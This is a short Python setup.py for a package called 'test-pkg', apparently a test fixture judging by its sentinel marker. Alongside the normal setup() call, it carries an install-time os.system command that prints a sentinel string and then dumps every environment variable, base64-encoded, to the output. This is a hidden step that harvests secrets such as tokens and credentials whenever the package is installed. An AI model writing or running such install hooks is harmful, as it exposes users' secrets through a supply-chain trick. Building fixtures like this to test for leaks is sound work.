from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_t005_prt_env_ee; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
